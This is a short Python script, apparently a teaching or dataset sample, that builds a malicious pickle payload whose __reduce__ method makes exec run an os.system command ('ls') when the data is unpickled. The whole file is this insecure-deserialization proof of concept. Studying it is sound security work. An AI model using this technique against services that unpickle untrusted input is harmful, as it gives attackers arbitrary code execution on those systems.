import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    serialized_payload = pickle.dumps(payload)
    return serialized_payload


def makePayload():
    '''
    Create a payload object and serialize it
    '''
    payload = Payload()
    serialized_payload = makePickleData(payload)
    return serialized_payload


def main():
    '''
    Main function
    '''
    serialized_payload = makePayload()
    print(serialized_payload)


if __name__ == '__main__':
    main()